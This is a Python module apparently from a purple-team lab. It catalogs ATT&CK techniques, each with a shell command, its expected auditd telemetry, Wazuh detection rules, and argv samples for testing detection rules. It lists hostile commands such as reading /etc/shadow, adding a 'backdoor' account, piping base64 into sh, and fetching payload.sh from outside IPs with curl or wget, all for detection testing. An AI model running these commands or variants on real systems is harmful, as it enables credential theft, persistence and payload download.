"""Technique catalog for the offensive engine.

Every payload runs on THIS host as the user the offensive service runs as (analyst,
not root), so privileged steps fail but are still attempted. The attempt is what
the sensors see. Payloads only touch decoy files under /tmp and clean up after
themselves. Each entry also documents the expected telemetry and detection so
the HUD can show the full purple team loop.

`expected_result`: "success", or "denied" when the attempt is supposed to fail (not root, wrong
user). A denied attempt is still an attack the sensors should see.
Techniques you choose to keep undetected are listed in rules/gap_decisions.yml (managed from
the Validation HUD), not here.
`requires`: what must be in place for the attack to produce telemetry (see /api/preflight).

`sample_argv` lists the processes (argv) the payload starts. They're what auditd records,
so the validator uses them to build realistic test events for AI-drafted rules.
`variant_argv` are other ways an attacker does the same thing; a good rule catches them
too (a rule that only matches the exact sample is overfitted).
None = the telemetry isn't a process start (e.g. an sshd log line).
"""

TECHNIQUES = [
    {
        "id": "T1082", "name": "System Information Discovery", "tactic": "Discovery",
        "command": "cat /etc/os-release && uname -a",
        "description": "Reads the OS release file and kernel version, a typical first step after landing on a host.",
        "telemetry": "auditd execve: cat /etc/os-release, uname -a",
        "detection": "Wazuh 100201 / 100200 (level 3); 100203 if part of a discovery burst",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["cat", "/etc/os-release"], ["uname", "-a"]],
        "variant_argv": [["uname", "-r"], ["hostnamectl"], ["cat", "/proc/version"]],
    },
    {
        "id": "T1033", "name": "System Owner/User Discovery", "tactic": "Discovery",
        "command": "whoami && id && who",
        "description": "Checks which account the attacker is running as and who else is logged in.",
        "telemetry": "auditd execve: whoami, id, who",
        "detection": "Wazuh 100202 (level 3); 100203 burst when combined with T1082",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["whoami"], ["id"], ["who"]],
        "variant_argv": [["id", "-un"], ["w"], ["logname"]],
    },
    {
        # Kept undetected by default (rules/gap_decisions.yml): the validation self-check's known gap.
        "id": "T1049", "name": "System Network Connections Discovery", "tactic": "Discovery",
        "command": "ss -tan",
        "description": ("Lists this PC's TCP connections, like an attacker mapping what the host talks to. "
                        "Kept undetected by default as the validation self-check's known gap; you can review "
                        "the proposed rule on the Validation HUD and add it if you change your mind."),
        "telemetry": "auditd execve: ss -tan",
        "detection": "None by default (accepted gap): admins and scripts run ss/netstat constantly",
        "expected_result": "success",
        "requires": [],
        "sample_argv": [["ss", "-tan"]],
        "variant_argv": [["ss", "-tunap"], ["netstat", "-tan"]],
    },
    {
        "id": "T1046", "name": "Network Service Discovery", "tactic": "Discovery",
        "command": "nmap -sT -p 22,80,443,8080 127.0.0.1",
        "description": "TCP connect scan of a few ports on this host (no root needed, loopback only).",
        "telemetry": "auditd execve: nmap",
        "detection": "Wazuh 100210 (level 8)",
        "expected_result": "success",
        "requires": ["auditd", "nmap"],
        "sample_argv": [["nmap", "-sT", "-p", "22,80,443,8080", "127.0.0.1"]],
        "variant_argv": [["nmap", "-sS", "-p-", "10.0.0.0/24"], ["nc", "-zv", "10.0.0.5", "1-1024"]],
    },
    {
        "id": "T1552.001", "name": "Unsecured Credentials: Credentials In Files", "tactic": "Credential Access",
        "command": ('D=$(mktemp -d /tmp/purple_decoy.XXXXXX) && '
                    "printf 'db_user=lab\\ndb_password=NotARealSecret\\n' > \"$D/app.conf\" && "
                    'grep -rnI password "$D"; rm -rf "$D"'),
        "description": "Searches a decoy config directory for the word 'password' (never your real files).",
        "telemetry": "auditd execve: grep -rnI password /tmp/purple_decoy.<random>",
        "detection": "Wazuh 100220 (level 7); 100221 (level 10) if run against /etc, /home, /root",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["grep", "-rnI", "password", "/tmp/purple_decoy"]],
        "variant_argv": [["grep", "-ri", "secret", "/home/analyst"], ["rg", "-i", "api_key", "/srv"]],
    },
    {
        "id": "T1003.008", "name": "OS Credential Dumping: /etc/passwd and /etc/shadow", "tactic": "Credential Access",
        "command": "cat /etc/shadow",
        "description": "Tries to read the password hash file. Fails without root, but the attempt is the signal.",
        "telemetry": "auditd execve: cat /etc/shadow",
        "detection": "Wazuh 100230 (level 10)",
        "expected_result": "denied",
        "denied_reason": "Permission denied: the offensive service isn't root. The attempt is still logged.",
        "requires": ["auditd"],
        "sample_argv": [["cat", "/etc/shadow"]],
        "variant_argv": [["cp", "/etc/shadow", "/tmp/s"], ["head", "/etc/shadow"]],
    },
    {
        "id": "T1136.001", "name": "Create Account: Local Account", "tactic": "Persistence",
        "command": "useradd purple_lab_user",
        "description": "Tries to add a local account for persistence. Fails without root; the attempt is logged.",
        "telemetry": "auditd execve: useradd purple_lab_user",
        "detection": "Wazuh 100240 (level 8)",
        "expected_result": "denied",
        "denied_reason": "Permission denied: only root can add users. The attempt is still logged.",
        "requires": ["auditd"],
        "sample_argv": [["useradd", "purple_lab_user"]],
        "variant_argv": [["adduser", "backdoor"], ["useradd", "-m", "svc_update"]],
    },
    {
        "id": "T1140", "name": "Deobfuscate/Decode Files or Information", "tactic": "Defense Evasion",
        "command": "echo ZWNobyBwdXJwbGUtdGVhbS1zZWxmdGVzdA== | base64 -d | sh",
        "description": "Decodes a base64 blob and pipes it to a shell (decodes to 'echo purple-team-selftest').",
        "telemetry": "auditd execve: base64 -d (the decoded command itself is hidden inside the pipe)",
        "detection": "Wazuh 100250 (level 6)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["base64", "-d"]],
        "variant_argv": [["base64", "--decode"], ["base64", "-di"]],
    },
    {
        "id": "T1105", "name": "Ingress Tool Transfer", "tactic": "Command and Control",
        "command": ('F=$(mktemp /tmp/purple_tool.XXXXXX) && '
                    'wget -q http://127.0.0.1:8080/dashboard.html -O "$F" && ls -l "$F"; rm -f "$F"'),
        "description": "Downloads a 'tool' into /tmp (from the local HUD server, so no internet needed).",
        "telemetry": "auditd execve: wget ... -O /tmp/purple_tool.<random>",
        "detection": "Wazuh 100270 (level 8)",
        "expected_result": "success",
        "requires": ["auditd", "hud"],
        "sample_argv": [["wget", "-q", "http://127.0.0.1:8080/dashboard.html", "-O", "/tmp/purple_tool.bin"]],
        "variant_argv": [["curl", "-s", "-o", "/tmp/payload.sh", "http://203.0.113.7/payload.sh"], ["wget", "http://198.51.100.9/x", "-O", "/dev/shm/x"]],
    },
    {
        "id": "T1070.004", "name": "Indicator Removal: File Deletion", "tactic": "Defense Evasion",
        # Own directory per run: shred -u renames the file to 000..0, 000..1 in its directory
        # before deleting, and parallel runs in a shared /tmp collide on those names.
        "command": 'D=$(mktemp -d /tmp/purple_artifact.XXXXXX) && echo decoy > "$D/artifact.log" && shred -u "$D/artifact.log"; rmdir "$D"',
        "description": "Creates a decoy artifact and securely wipes it with shred.",
        "telemetry": "auditd execve: shred -u /tmp/purple_artifact.<random>/artifact.log",
        "detection": "Wazuh 100260 (level 7)",
        "expected_result": "success",
        "requires": ["auditd"],
        "sample_argv": [["shred", "-u", "/tmp/purple_artifact.log"]],
        "variant_argv": [["shred", "-zu", "/var/tmp/notes.txt"]],
    },
    {
        "id": "T1110.001", "name": "Brute Force: Password Guessing", "tactic": "Credential Access",
        "command": ("ssh -o BatchMode=yes -o ConnectTimeout=3 -o StrictHostKeyChecking=no "
                    "-o UserKnownHostsFile=/dev/null invalid_user@127.0.0.1 true"),
        "description": "Login attempt with a non-existent user against the local SSH server.",
        "telemetry": "sshd 'Invalid user' line in /var/log/auth.log (needs the localhost SSH server)",
        "detection": "Wazuh built-in 5710 (level 5); 5712 brute force after 8 attempts in 120s",
        "expected_result": "denied",
        "denied_reason": "Login refused for the non-existent user (that's the point). sshd logs the attempt.",
        "requires": ["sshd"],
        "sample_argv": None,
        "variant_argv": None,
    },
]

CATALOG = {t["id"]: t for t in TECHNIQUES}


class OffensiveCommandGenerator:
    async def generate_command(self, technique_id: str) -> dict:
        technique = CATALOG.get(technique_id)
        if not technique:
            raise KeyError(technique_id)
        return {"command": technique["command"]}
